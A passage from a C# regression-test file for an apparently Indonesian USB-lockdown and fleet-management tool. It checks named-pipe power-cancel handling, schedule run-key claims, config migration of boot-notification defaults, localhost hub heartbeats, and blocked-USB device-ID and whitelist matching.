                            using (System.IO.Pipes.NamedPipeServerStream psCan462 = new System.IO.Pipes.NamedPipeServerStream(System.IO.Pipes.PipeDirection.InOut, true, false, phCan462))
                            {
                                psCan462.WaitForConnection();
                                using (StreamReader srCan462 = new StreamReader(psCan462, System.Text.Encoding.UTF8, false, 256, true))
                                {
                                    recvCan462 = srCan462.ReadLine() ?? string.Empty;
                                }
                                byte[] okCan462 = System.Text.Encoding.UTF8.GetBytes("OK\n");
                                psCan462.Write(okCan462, 0, okCan462.Length);
                                psCan462.Flush();
                            }
                        }
                        catch { }
                        finally { try { canDone462.Set(); } catch { } }
                    });
                    canThr462.IsBackground = true;
                    canThr462.Start();
                    bool sentCan462 = IntrusionCaptureHelper.SendPowerCancelOverOneShotPipe(pCancel462, "Masih dipakai input data laporan");
                    bool waitedCan462 = canDone462.WaitOne(3000);
                    canThr462.Join(1000);
                    if (waitedCan462 || !canThr462.IsAlive) canDone462.Close();
                    if (!sentCan462 || !recvCan462.StartsWith("CANCEL:", StringComparison.Ordinal))
                    {
                        Console.Error.WriteLine("T462.c3 failed: loopback duplex pipe power cancel failed");
                        Environment.Exit(462);
                    }
                }

                // Stale cancelSeq rejection
                string dir462 = Path.Combine(tempDir, "t462_audit");
                Directory.CreateDirectory(dir462);
                using (UsbEngine e462 = new UsbEngine(dir462, true))
                {
                    int curSeq462 = IntrusionCaptureHelper.ReadPowerPopupCancelSeq();
                    if (e462.HandleUserCancelPowerSchedule("Shutdown", "Alasan sah valid", "Jadwal", curSeq462 + 77))
                    {
                        Console.Error.WriteLine("T462.d failed: stale expectedCancelSeq must be rejected");
                        Environment.Exit(462);
                    }
                    // Atomic schedule run-key claim wins exactly once
                    if (!e462.TryClaimScheduleRunKeyAtomic("PowerScheduleLastRunKey", "2026-12-04|17:30|Shutdown", false) ||
                        e462.TryClaimScheduleRunKeyAtomic("PowerScheduleLastRunKey", "2026-12-04|17:30|Shutdown", false))
                    {
                        Console.Error.WriteLine("T462.e failed: TryClaimScheduleRunKeyAtomic exact key failed");
                        Environment.Exit(462);
                    }
                    if (!e462.TryClaimScheduleRunKeyAtomic("MsgScheduleLastRunKey", "2026-12-04|16:50|MSG", true) ||
                        e462.TryClaimScheduleRunKeyAtomic("MsgScheduleLastRunKey", "2026-12-04|16:50|MSG", true))
                    {
                        Console.Error.WriteLine("T462.f failed: TryClaimScheduleRunKeyAtomic CSV key failed");
                        Environment.Exit(462);
                    }
                    // ImportConfigFile preserves local MsgScheduleLastRunKey on Standalone
                    string bak462 = Path.Combine(dir462, "bak462.usblock");
                    e462.ExportConfigFile(bak462);
                    e462.ImportConfigFile(bak462);
                    if (e462.TryClaimScheduleRunKeyAtomic("MsgScheduleLastRunKey", "2026-12-04|16:50|MSG", true))
                    {
                        Console.Error.WriteLine("T462.g failed: ImportConfigFile wiped local MsgScheduleLastRunKey");
                        Environment.Exit(462);
                    }
                }

                // Multiline flood normalization
                string flood462 = "Baris1" + new string('\n', 1990) + "Baris2";
                string normFlood462 = UsbEngine.NormalizeBoundedTelegramAgentBody(flood462, 6, 420);
                if (normFlood462.Length > 425 || normFlood462.Split('\n').Length > 6)
                {
                    Console.Error.WriteLine("T462.h failed: NormalizeBoundedTelegramAgentBody did not collapse vertical flood");
                    Environment.Exit(462);
                }

                // LastScreenMsgReplyChatId persists across Hub restart/reload
                string reg462 = Path.Combine(dir462, "reg462.json");
                using (FleetHubServer h462a = new FleetHubServer(reg462, 0, "KEY462_SECRET_7777", true, null, null, null))
                {
                    string herr462a;
                    if (!h462a.Start(out herr462a)) Environment.Exit(462);
                    try
                    {
                        string u462 = "http://127.0.0.1:" + h462a.BoundPort;
                        string st462, gr462, al462, ph462, er462;
                        List<FleetCommandItem> cm462;
                        if (!FleetAgentClient.SendHeartbeat(u462, "KEY462_SECRET_7777",
                            new Dictionary<string, object> { { "deviceId", "ND462A" }, { "hwHash", "HW462A" }, { "machineName", "PC-462" }, { "version", BuildVersion.Short } },
                            out st462, out gr462, out al462, out ph462, out cm462, out er462)) Environment.Exit(462);
                        FleetNodeRecord app462, mn462;
                        bool self462;
                        if (!h462a.ApproveNode("ND462A", string.Empty, out app462)) Environment.Exit(462);
                        if (!h462a.QueueCommandToExactDeviceId("ND462A", "SCREEN_MSG", "Tes persistensi", "", "555666777", out mn462, out self462)) Environment.Exit(462);
                    }
                    finally { h462a.Stop(); }
                }
                using (FleetHubServer h462b = new FleetHubServer(reg462, 0, "KEY462_SECRET_7777", true, null, null, null))
                {
                    string herr462b;
                    if (!h462b.Start(out herr462b)) Environment.Exit(462);
                    try
                    {
                        FleetNodeRecord rel462 = h462b.FindNodeByExactDeviceId("ND462A");
                        if (rel462 == null || rel462.LastScreenMsgReplyChatId != "555666777")
                        {
                            Console.Error.WriteLine("T462.i failed: LastScreenMsgReplyChatId lost after Hub reload");
                            Environment.Exit(462);
                        }
                    }
                    finally { h462b.Stop(); }
                }
            }

            // Test 463 (v4.4.3 2nd-Pass Adversarial Audit Regressions):
            // 1. Stale SaveSecurityConfig (both normal and lockoutDirty=true) preserves atomically-claimed Power/Msg/Wake schedule run keys
            // 2. HandleUserBroadcastReply on unreachable Agent returns false WITHOUT writing a false USER_REPLY local log
            {
                string dir463 = Path.Combine(tempDir, "t463_audit2");
                Directory.CreateDirectory(dir463);
                using (UsbEngine e463 = new UsbEngine(dir463, true))
                {
                    // Snapshot stale cfg BEFORE atomic schedule claims happen on disk
                    e463.SavePowerScheduleConfig(true, "Shutdown", "1,2,3,4,5", "17:30", 60, "Tes 463");
                    System.Reflection.MethodInfo mLoad463 = typeof(UsbEngine).GetMethod("LoadSecurityConfig", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic, null, Type.EmptyTypes, null);
                    System.Reflection.MethodInfo mSave463 = typeof(UsbEngine).GetMethod("SaveSecurityConfig", System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic, null, new Type[] { typeof(Dictionary<string, object>) }, null);
                    if (mLoad463 == null || mSave463 == null)
                    {
                        Console.Error.WriteLine("T463.a0 failed: reflection lookup for Load/SaveSecurityConfig failed");
                        Environment.Exit(463);
                    }
                    Dictionary<string, object> staleCfg463 = (Dictionary<string, object>)mLoad463.Invoke(e463, null);
                    if (!e463.TryClaimScheduleRunKeyAtomic("PowerScheduleLastRunKey", "2026-12-04|17:30|Shutdown", false) ||
                        !e463.TryClaimScheduleRunKeyAtomic("MsgScheduleLastRunKey", "2026-12-04|16:50|MSG", true) ||
                        !e463.TryClaimScheduleRunKeyAtomic("WakeScheduleLastRunKey_LAB1", "2026-12-04|07:30|WOL", false))
                    {
                        Console.Error.WriteLine("T463.a failed: initial atomic schedule claims failed");
                        Environment.Exit(463);
                    }
                    // Concurrent normal SaveSecurityConfig with stale cfg must NOT clobber any of the 3 claimed keys
                    staleCfg463["FileAuditEnabled"] = false;
                    mSave463.Invoke(e463, new object[] { staleCfg463 });
                    if (e463.TryClaimScheduleRunKeyAtomic("PowerScheduleLastRunKey", "2026-12-04|17:30|Shutdown", false) ||
                        e463.TryClaimScheduleRunKeyAtomic("MsgScheduleLastRunKey", "2026-12-04|16:50|MSG", true) ||
                        e463.TryClaimScheduleRunKeyAtomic("WakeScheduleLastRunKey_LAB1", "2026-12-04|07:30|WOL", false))
                    {
                        Console.Error.WriteLine("T463.b failed: stale SaveSecurityConfig clobbered claimed schedule run keys");
                        Environment.Exit(463);
                    }
                    // Concurrent lockoutDirty=true SaveSecurityConfig must ALSO preserve Power & Msg run keys
                    Dictionary<string, object> staleLock463 = new Dictionary<string, object>(staleCfg463, StringComparer.OrdinalIgnoreCase);
                    staleLock463["PowerScheduleLastRunKey"] = "";
                    staleLock463["MsgScheduleLastRunKey"] = "";
                    staleLock463["__LockoutDirty"] = true;
                    mSave463.Invoke(e463, new object[] { staleLock463 });
                    if (e463.TryClaimScheduleRunKeyAtomic("PowerScheduleLastRunKey", "2026-12-04|17:30|Shutdown", false) ||
                        e463.TryClaimScheduleRunKeyAtomic("MsgScheduleLastRunKey", "2026-12-04|16:50|MSG", true))
                    {
                        Console.Error.WriteLine("T463.c failed: lockoutDirty SaveSecurityConfig clobbered Power/Msg schedule run keys");
                        Environment.Exit(463);
                    }
                }

                // Unreachable Agent reply must return false AND leave zero USER_REPLY log lines
                string dir463Ag = Path.Combine(tempDir, "t463_agent_fail");
                Directory.CreateDirectory(dir463Ag);
                using (UsbEngine ag463 = new UsbEngine(dir463Ag, true))
                {
                    ag463.SaveFleetAndNotifyConfig("Agent", "PC-463", "LAB-X", 47821, "http://127.0.0.1:1", "KEY463_SECRET_0000", false, true, false, false, true, "", "", "");
                    bool ok463 = ag463.HandleUserBroadcastReply("Balasan yang gagal kirim", "Pesan Admin", "");
                    DashboardState st463 = ag463.GetDashboardData();
                    bool hasFalseReplyLog = false;
                    if (st463.LogEntries != null)
                    {
                        for (int li = 0; li < st463.LogEntries.Count; li++)
                        {
                            if (st463.LogEntries[li] != null && st463.LogEntries[li].Badge == "BALASAN")
                            {
                                hasFalseReplyLog = true;
                                break;
                            }
                        }
                    }
                    if (ok463 || hasFalseReplyLog)
                    {
                        Console.Error.WriteLine("T463.d failed: failed Agent reply returned true or logged bogus USER_REPLY");
                        Environment.Exit(463);
                    }
                }
            }

            // Test 464 (v4.4.6 Optional Laporan Boot + 1x Upgrade Migration + Hub Policy Gate):
            // 1. Models default BootNotifyEnabled=false & WebcamOnViolation=false
            // 2. Legacy security.json & client_policy.json (pre-v4.4.6 with BootNotifyEnabled=true & no BootNotifyDefaultMigrated)
            //    auto-migrate ONCE to false; afterwards explicit admin toggle back to true persists cleanly
            // 3. IsRoutineNormalBootEvent suppresses routine "PC Dinyalakan" while preserving Safe Mode, Watchdog & security alerts
            // 4. Coordinator Hub gates legacy Agent "PC Dinyalakan" by Kebijakan Klien -> Laporan Boot (default/group)
            {
                DashboardState defDs464 = new DashboardState();
                ClientPolicyState defCp464 = new ClientPolicyState();
                if (defDs464.BootNotifyEnabled || defDs464.WebcamOnViolation ||
                    defCp464.BootNotifyEnabled || defCp464.WebcamOnViolation)
                {
                    Console.Error.WriteLine("T464.a failed: model defaults must have BootNotifyEnabled=false and WebcamOnViolation=false");
                    Environment.Exit(464);
                }
                if (!UsbEngine.IsRoutineNormalBootEvent("INFO", "PC Dinyalakan", "Boot: Normal · Mode: Mode Ketat · Guard: Aktif") ||
                    !UsbEngine.IsRoutineNormalBootEvent("ALERT", "PC Dinyalakan", "Boot: Normal (Grup: LAB-1)") ||
                    UsbEngine.IsRoutineNormalBootEvent("INFO", "PC Dinyalakan", "Boot: Safe Mode (Minimal)") ||
                    UsbEngine.IsRoutineNormalBootEvent("ALERT", "Windows Safe Mode Terdeteksi", "PC masuk ke Safe Mode") ||
                    UsbEngine.IsRoutineNormalBootEvent("ALERT", "Auto-Guard Dipulihkan", "Auto-Guard sempat berhenti paksa") ||
                    UsbEngine.IsRoutineNormalBootEvent("USB_BLOCKED", "PC Dinyalakan", "Boot: Normal"))
                {
                    Console.Error.WriteLine("T464.b failed: IsRoutineNormalBootEvent classification mismatch");
                    Environment.Exit(464);
                }

                // Legacy security.json + client_policy.json 1x upgrade migration & post-migration opt-in persistence
                string dir464Mig = Path.Combine(tempDir, "t464_mig");
                string cfgDir464 = Path.Combine(dir464Mig, "config");
                Directory.CreateDirectory(cfgDir464);
                File.WriteAllText(Path.Combine(cfgDir464, "security.json"),
                    "{\"FleetRole\":\"Coordinator\",\"BootNotifyEnabled\":true,\"ScreenshotOnViolation\":true,\"WebcamOnViolation\":false}",
                    System.Text.Encoding.UTF8);
                File.WriteAllText(Path.Combine(cfgDir464, "client_policy.json"),
                    "{\"Format\":\"DaysprojectUSBLockClientPolicy_v1\",\"Security\":{\"BootNotifyEnabled\":true,\"ScreenshotOnViolation\":true},\"Whitelist\":[],\"Blacklist\":[],\"Groups\":{\"KASIR\":{\"Security\":{\"BootNotifyEnabled\":true},\"Whitelist\":[],\"Blacklist\":[]}}}",
                    System.Text.Encoding.UTF8);
                using (UsbEngine migEng464 = new UsbEngine(dir464Mig, true))
                {
                    DashboardState stMig1 = migEng464.GetDashboardData();
                    if (stMig1.BootNotifyEnabled || stMig1.ClientPolicy.BootNotifyEnabled ||
                        !stMig1.GroupClientPolicies.ContainsKey("KASIR") || stMig1.GroupClientPolicies["KASIR"].BootNotifyEnabled)
                    {
                        Console.Error.WriteLine("T464.c failed: legacy BootNotifyEnabled=true did not auto-migrate to false");
                        Environment.Exit(464);
                    }
                    // Admin deliberately enables Laporan Boot back ON -> must persist across reload!
                    migEng464.SaveFleetAndNotifyConfig("Coordinator", "SRV-464", "", 47821, "", "", true, true, false, true, true, "", "", "", "", true);
                    migEng464.SetClientPolicyBoolFlag("BootNotifyEnabled", true, "Enable Default Boot 464");
                    migEng464.SetClientPolicyBoolFlag("KASIR", "BootNotifyEnabled", true, "Enable KASIR Boot 464");
                }
                using (UsbEngine migEng464Reload = new UsbEngine(dir464Mig, true))
                {
                    DashboardState stMig2 = migEng464Reload.GetDashboardData();
                    if (!stMig2.BootNotifyEnabled || !stMig2.ClientPolicy.BootNotifyEnabled ||
                        !stMig2.GroupClientPolicies.ContainsKey("KASIR") || !stMig2.GroupClientPolicies["KASIR"].BootNotifyEnabled)
                    {
                        Console.Error.WriteLine("T464.d failed: post-migration explicit BootNotifyEnabled=true did not persist");
                        Environment.Exit(464);
                    }
                }

                // Coordinator Hub gates legacy Agent "PC Dinyalakan" by Kebijakan Klien -> Laporan Boot (default/group)
                string dir464 = Path.Combine(tempDir, "t464_bootspam");
                Directory.CreateDirectory(dir464);
                using (UsbEngine hubEng464 = new UsbEngine(dir464, true))
                {
                    string reg464 = Path.Combine(dir464, "reg464.json");
                    int port464;
                    string err464;
                    if (!hubEng464.StartFleetHubForTest(reg464, "KEY464_SECRET_8888", out port464, out err464))
                    {
                        Console.Error.WriteLine("T464.e failed: StartFleetHubForTest failed");
                        Environment.Exit(464);
                    }
                    try
                    {
                        if (hubEng464.IsClientNormalBootNotifyAllowedForGroup("") ||
                            hubEng464.IsClientNormalBootNotifyAllowedForGroup("LAB-1"))
                        {
                            Console.Error.WriteLine("T464.e2 failed: default client normal boot notify must be false");
                            Environment.Exit(464);
                        }
                        string prevHw464 = FleetAgentClient.LocalHardwareHash;
                        FleetAgentClient.LocalHardwareHash = "HW464A";
                        try
                        {
                        string u464 = "http://127.0.0.1:" + port464;
                        string st464, gr464, al464, ph464, er464;
                        List<FleetCommandItem> cm464;
                        if (!FleetAgentClient.SendHeartbeat(u464, "KEY464_SECRET_8888",
                            new Dictionary<string, object> { { "deviceId", "ND464A" }, { "hwHash", "HW464A" }, { "machineName", "PC-BOOT464" }, { "version", BuildVersion.Short } },
                            out st464, out gr464, out al464, out ph464, out cm464, out er464))
                        {
                            Console.Error.WriteLine("T464.f failed: heartbeat failed");
                            Environment.Exit(464);
                        }
                        string lbl464;
                        if (!hubEng464.ApproveFleetNodeFromDesktop("ND464A", out lbl464))
                        {
                            Console.Error.WriteLine("T464.f2 failed: approve failed");
                            Environment.Exit(464);
                        }
                        string sendErr464;
                        if (!FleetAgentClient.SendEventDetailed(u464, "KEY464_SECRET_8888", "ND464A", "INFO",
                            "PC Dinyalakan", "Boot: Normal · Mode: Mode Ketat · Guard: Aktif", string.Empty,
                            null, null, out sendErr464))
                        {
                            Console.Error.WriteLine("T464.g failed: legacy boot event POST failed: " + sendErr464);
                            Environment.Exit(464);
                        }
                        }
                        finally { FleetAgentClient.LocalHardwareHash = prevHw464; }
                        bool sawHubBoot464 = false;
                        for (int waitI = 0; waitI < 25; waitI++)
                        {
                            DashboardState ds464 = hubEng464.GetDashboardData();
                            if (ds464.LogEntries != null)
                            {
                                for (int li = 0; li < ds464.LogEntries.Count; li++)
                                {
                                    LogEntryItem le464 = ds464.LogEntries[li];
                                    if (le464 != null && le464.Badge == "BOOT" &&
                                        le464.Message != null && le464.Message.IndexOf("ND464A", StringComparison.Ordinal) >= 0)
                                    {
                                        sawHubBoot464 = true;
                                        break;
                                    }
                                }
                            }
                            if (sawHubBoot464) break;
                            System.Threading.Thread.Sleep(80);
                        }
                        if (!sawHubBoot464)
                        {
                            Console.Error.WriteLine("T464.h failed: Hub did not record suppressed legacy boot event as HUB_BOOT (BOOT)");
                            Environment.Exit(464);
                        }
                        // Enabling Kebijakan Klien -> Laporan Boot flips Hub gate to allow forwarding
                        hubEng464.SetClientPolicyBoolFlag("BootNotifyEnabled", true, "Test Allow Boot 464");
                        if (!hubEng464.IsClientNormalBootNotifyAllowedForGroup(""))
                        {
                            Console.Error.WriteLine("T464.i failed: Hub gate did not honor enabled ClientPolicy BootNotifyEnabled");
                            Environment.Exit(464);
                        }
                    }
                    finally { hubEng464.StopFleetHubServer(); }
                }
            }

            // Test 465 (v4.4.7 GPO/Driver-Blocked USB Alert Detection & Whitelist Auto-Reinstall Policy):
            // 1. IsBlockedUsbProblemCode matches Windows GPO/service/disabled problem codes (1, 18, 22, 28, 32, 48) and rejects 0, 10, 43
            // 2. ShouldTriggerBlockedUsbAlertForNode alerts once for new GPO-blocked plug-ins, suppresses baseline & repeated passes while plugged in
            // 3. Specific STORAGE\VOLUME\_??_USBSTOR#... IDs match whitelist serial/extra IDs & AllowInstanceIDs while generic STORAGE\Volume stays blocked
            // 4. IsSafeRemovableUsbNodeForReinstall allows stuck USB/USBSTOR/STORAGE\VOLUME nodes and strictly blocks hubs/controllers/started nodes
            // 5. BuildBlockedUsbInlineMarkup matches ProcessQueuedAlertWorkItem reqId extraction regex for Agent -> Hub -> Telegram USB_BLOCKED relay
            {
                if (!UsbEngine.IsBlockedUsbProblemCode(1U) ||
                    !UsbEngine.IsBlockedUsbProblemCode(18U) ||
                    !UsbEngine.IsBlockedUsbProblemCode(22U) ||
                    !UsbEngine.IsBlockedUsbProblemCode(28U) ||
                    !UsbEngine.IsBlockedUsbProblemCode(32U) ||
                    !UsbEngine.IsBlockedUsbProblemCode(48U) ||
                    UsbEngine.IsBlockedUsbProblemCode(0U) ||
                    UsbEngine.IsBlockedUsbProblemCode(10U) ||
                    UsbEngine.IsBlockedUsbProblemCode(43U))
                {
                    Console.Error.WriteLine("T465.a failed: IsBlockedUsbProblemCode classification mismatch");
                    Environment.Exit(465);
                }

                if (!UsbEngine.ShouldTriggerBlockedUsbAlertForNode(true, false, true, 28U, true, false) ||
                    !UsbEngine.ShouldTriggerBlockedUsbAlertForNode(true, false, true, 32U, true, false) ||
                    !UsbEngine.ShouldTriggerBlockedUsbAlertForNode(true, false, true, 22U, true, false) ||
                    !UsbEngine.ShouldTriggerBlockedUsbAlertForNode(true, true, false, 0U, false, false) ||
                    UsbEngine.ShouldTriggerBlockedUsbAlertForNode(true, false, true, 28U, false, false) ||
                    UsbEngine.ShouldTriggerBlockedUsbAlertForNode(true, false, true, 28U, true, true) ||
                    UsbEngine.ShouldTriggerBlockedUsbAlertForNode(true, false, true, 43U, true, false) ||
                    UsbEngine.ShouldTriggerBlockedUsbAlertForNode(false, false, true, 28U, true, false))
                {
                    Console.Error.WriteLine("T465.b failed: ShouldTriggerBlockedUsbAlertForNode decision mismatch");
                    Environment.Exit(465);
                }

                string specVol465 = @"STORAGE\VOLUME\_??_USBSTOR#DISK&VEN_SANDISK&PROD_ULTRA&REV_1.00#SN465XYZ&0#{53f56307-b6bf-11d0-94f2-00a0c91efb8b}";
                string normDisk465 = UsbEngine.ExtractNormalizedStorageDiskIdFromVolumeOrWpd(specVol465);
                if (!UsbEngine.IsSafeSpecificUsbPolicyId(specVol465) ||
                    UsbEngine.IsSafeSpecificUsbPolicyId(@"STORAGE\Volume") ||
                    UsbEngine.IsSafeSpecificUsbPolicyId(@"STORAGE\VOLUME\*") ||
                    UsbEngine.IsSafeSpecificUsbPolicyId(@"STORAGE\VOLUME\_??_USBSTOR#GENDISK#SN465XYZ&0") ||
                    !UsbEngine.IsSerialBoundaryMatch(specVol465, "SN465XYZ") ||
                    !UsbEngine.DoesSwdWpdMatchUsbStorBase(specVol465, @"USBSTOR\DISK&VEN_SANDISK&PROD_ULTRA&REV_1.00") ||
                    !string.Equals(normDisk465, @"USBSTOR\DISK&VEN_SANDISK&PROD_ULTRA&REV_1.00\SN465XYZ&0", StringComparison.OrdinalIgnoreCase))
                {
                    Console.Error.WriteLine("T465.c failed: specific STORAGE\\VOLUME policy/serial matching failed");
                    Environment.Exit(465);
                }

                Dictionary<string, object> wl465Entry = new Dictionary<string, object>
                {
                    { "HardwareId", @"USB\VID_0781&PID_5581" },
                    { "InstanceId", @"USB\VID_0781&PID_5581\SN465XYZ" },
                    { "SerialNumber", "SN465XYZ" },
                    { "MatchScope", "Serial" },
                    { "IsStorage", true },
                    { "ExtraHardwareIds", new object[] { @"USBSTOR\DISK&VEN_SANDISK&PROD_ULTRA&REV_1.00", @"USBSTOR\DISK&VEN_SANDISK&PROD_ULTRA&REV_1.00\SN465XYZ&0", specVol465, @"STORAGE\Volume" } }
                };
                List<string> hw465, inst465;
                UsbEngine.BuildAllowDevicePolicyLists(new List<Dictionary<string, object>> { wl465Entry }, new Dictionary<string, object>(), out hw465, out inst465);
                bool hasSpecVol465 = false;
                bool hasGenVol465 = false;
                for (int i465 = 0; i465 < inst465.Count; i465++)
                {
                    if (string.Equals(inst465[i465], specVol465, StringComparison.OrdinalIgnoreCase)) hasSpecVol465 = true;
                    if (string.Equals(inst465[i465], @"STORAGE\Volume", StringComparison.OrdinalIgnoreCase)) hasGenVol465 = true;
                }
                for (int i465 = 0; i465 < hw465.Count; i465++)
                {
                    if (string.Equals(hw465[i465], @"STORAGE\Volume", StringComparison.OrdinalIgnoreCase)) hasGenVol465 = true;
                }
                if (!hasSpecVol465 || hasGenVol465 ||
                    !UsbEngine.DoesWhitelistEntryMatchChain(new List<string> { specVol465 }, wl465Entry) ||
                    !UsbEngine.IsVolumeOrWpdMatchingPresentDisks(specVol465, new HashSet<string>(StringComparer.OrdinalIgnoreCase) { @"USBSTOR\DISK&VEN_SANDISK&PROD_ULTRA&REV_1.00\SN465XYZ&0" }))
                {
                    Console.Error.WriteLine("T465.d failed: AllowInstanceIDs or whitelist volume matching mismatch");
                    Environment.Exit(465);
                }

                Dictionary<string, PnpNode> g465 = new Dictionary<string, PnpNode>(StringComparer.OrdinalIgnoreCase);
                PnpNode stuckFlash465 = new PnpNode { InstanceId = @"USB\VID_0781&PID_5581\SN465XYZ", Present = true, IsStarted = false, HasProblem = true, ProblemCode = 28U };
                PnpNode stuckVol465 = new PnpNode { InstanceId = specVol465, Present = true, IsStarted = false, HasProblem = true, ProblemCode = 28U };
                PnpNode stuckHub465 = new PnpNode { InstanceId = @"USB\ROOT_HUB30\4&12345&0&0", Service = "USBHUB3", Present = true, IsStarted = false, HasProblem = true, ProblemCode = 28U };
                PnpNode startedFlash465 = new PnpNode { InstanceId = @"USB\VID_0781&PID_5581\SN465RUN", Present = true, IsStarted = true, HasProblem = false, ProblemCode = 0U };
                g465[stuckFlash465.InstanceId] = stuckFlash465;
                g465[stuckVol465.InstanceId] = stuckVol465;
                g465[stuckHub465.InstanceId] = stuckHub465;
                g465[startedFlash465.InstanceId] = startedFlash465;
                if (!UsbEngine.IsSafeRemovableUsbNodeForReinstall(stuckFlash465, g465) ||
                    !UsbEngine.IsSafeRemovableUsbNodeForReinstall(stuckVol465, g465) ||
                    UsbEngine.IsSafeRemovableUsbNodeForReinstall(stuckHub465, g465) ||
                    UsbEngine.IsSafeRemovableUsbNodeForReinstall(startedFlash465, g465))
                {
                    Console.Error.WriteLine("T465.e failed: IsSafeRemovableUsbNodeForReinstall safety guard mismatch");
                    Environment.Exit(465);
                }

                string mk465 = UsbEngine.BuildBlockedUsbInlineMarkup("PC465", "A9B8C7");
                System.Text.RegularExpressions.Match m465 = System.Text.RegularExpressions.Regex.Match(mk465, "\"callback_data\":\"(?:WL|BL):[^:\"]+:([A-Za-z0-9]+)\"");
                if (!m465.Success || !string.Equals(m465.Groups[1].Value, "A9B8C7", StringComparison.Ordinal))
                {
                    Console.Error.WriteLine("T465.f failed: BuildBlockedUsbInlineMarkup did not match Agent USB_BLOCKED reqId regex");
                    Environment.Exit(465);
                }
            }
        }
    }
}
#endif
